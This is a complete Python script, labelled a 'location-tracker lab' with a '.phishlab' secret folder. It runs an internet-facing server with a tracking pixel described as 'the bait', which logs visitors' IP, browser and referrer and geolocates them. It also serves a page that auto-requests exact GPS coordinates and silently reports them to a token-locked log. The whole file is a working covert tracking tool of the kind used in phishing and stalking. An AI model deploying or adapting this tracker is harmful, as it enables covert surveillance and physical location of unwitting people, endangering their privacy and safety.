#!/usr/bin/env python3
"""ShedLabs location-tracker lab v3 — WAN-reachable + token-locked.
1) /pixel.gif         — 1x1 beacon (no token — it IS the bait): logs IP, UA, referrer, city.
2) /gps               — page that auto-runs geolocation; the report carries the token.
3) /gps_report?k=...  — exact GPS post; ONLY works with the lab secret.
4) /log?k=...         — the captured hits; ONLY with the lab secret.
The secret lives in ~/.phishlab/tracker.secret (created on first start, mode 600).
"""
import json, os, time, urllib.request
from http.server import BaseHTTPRequestHandler, HTTPServer
from urllib.parse import urlparse, parse_qs

SECRET_DIR = os.path.expanduser("~/.phishlab")
SECRET_FILE = os.path.join(SECRET_DIR, "tracker.secret")
os.makedirs(SECRET_DIR, exist_ok=True)
if not os.path.exists(SECRET_FILE):
    with open(SECRET_FILE, "w") as f:
        f.write(__import__("secrets").token_hex(12))
    os.chmod(SECRET_FILE, 0o600)
TOKEN = open(SECRET_FILE).read().strip()

LOG = []
def log_entry(ip, ua, ref, note=""):
    entry = {"time": time.strftime("%H:%M:%S"), "ip": ip, "ua": ua[:80], "ref": (ref or "")[:80], "note": note}
    try:
        geo = json.loads(urllib.request.urlopen(f"http://ip-api.com/json/{ip}?fields=city,regionName,country,lat,lon", timeout=4).read())
        entry["city"] = f"{geo.get('city','')}, {geo.get('regionName','')}, {geo.get('country','')}"
        entry["lat"], entry["lon"] = geo.get("lat"), geo.get("lon")
    except Exception:
        entry["city"] = "geo-lookup unavailable"
    LOG.insert(0, entry)
    return entry

PIXEL = b"\x47\x49\x46\x38\x39\x61\x01\x00\x01\x00\x80\x00\x00\xff\xff\xff\x00\x00\x00\x21\xf9\x04\x01\x00\x00\x00\x00\x2c\x00\x00\x00\x00\x01\x00\x01\x00\x00\x02\x02\x44\x01\x00\x3b"

class H(BaseHTTPRequestHandler):
    def log_message(self, *a): pass
    def _client(self):
        return self.client_address[0]
    def do_GET(self):
        p = urlparse(self.path)
        ua = self.headers.get("User-Agent", "")
        ref = self.headers.get("Referer", "")
        if p.path == "/pixel.gif":
            log_entry(self._client(), ua, ref, "PIXEL HIT — beacon loaded")
            self.send_response(200); self.send_header("Content-Type", "image/gif")
            self.send_header("Cache-Control", "no-store"); self.end_headers()
            self.wfile.write(PIXEL)
        elif p.path == "/gps":
            html = f"""<!doctype html><html><head><meta name="viewport" content="width=device-width,initial-scale=1">
<title>tracker lab</title><style>body{{background:#000;color:#22c55e;font-family:monospace;padding:24px}}
h1{{color:#fff}}#out{{color:#fff;font-size:20px;margin-top:16px}}.dim{{color:#555}}</style></head><body>
<h1>LOCATION TRACKER LAB</h1>
<p class="dim">a 1x1 pixel is loaded from this page. the script runs automatically.</p>
<div id="out">reading location...</div>
<script>
(function(){{
  var pixel = document.createElement('img');
  pixel.src = '/pixel.gif';
  document.body.appendChild(pixel);
  function grab(){{
    navigator.geolocation.getCurrentPosition(function(pos){{
      var lat=pos.coords.latitude, lon=pos.coords.longitude;
      document.getElementById('out').textContent='EXACT GPS CAPTURED: '+lat.toFixed(6)+', '+lon.toFixed(6);
      fetch('/gps_report?k={TOKEN}&lat='+lat+'&lon='+lon);
    }},function(err){{
      document.getElementById('out').textContent='BLOCKED BY PROMPT: '+err.message;
    }},{{enableHighAccuracy:true}});
  }}
  grab();
}})();
</script></body></html>"""
            self.send_response(200); self.send_header("Content-Type", "text/html"); self.end_headers()
            self.wfile.write(html.encode())
        elif p.path.startswith("/gps_report"):
            q = parse_qs(p.query)
            if q.get("k", [""])[0] != TOKEN:
                self.send_response(403); self.end_headers(); self.wfile.write(b"forbidden"); return
            lat, lon = q.get("lat", ["?"])[0], q.get("lon", ["?"])[0]
            log_entry(self._client(), ua, ref, f"GPS POST — exact coords {lat}, {lon} (silent)")
            self.send_response(200); self.end_headers(); self.wfile.write(b"ok")
        elif p.path == "/log":
            q = parse_qs(p.query)
            if q.get("k", [""])[0] != TOKEN:
                self.send_response(403); self.end_headers(); self.wfile.write(b"forbidden"); return
            self.send_response(200); self.send_header("Content-Type", "text/plain"); self.end_headers()
            out = "TRACKER LAB v3 — captured:\n" + "=" * 42 + "\n"
            for e in LOG:
                out += f"[{e['time']}] {e['note']}\n  ip: {e['ip']}  ({e.get('city','')})\n  ua: {e['ua']}\n  ref: {e['ref']}\n"
            self.wfile.write(out.encode())
        else:
            self.send_response(404); self.end_headers()
    def do_POST(self):
        self.do_GET()

if __name__ == "__main__":
    print(f"tracker lab v3 on :8004 — secret in {SECRET_FILE}")
    HTTPServer(("0.0.0.0", 8004), H).serve_forever()
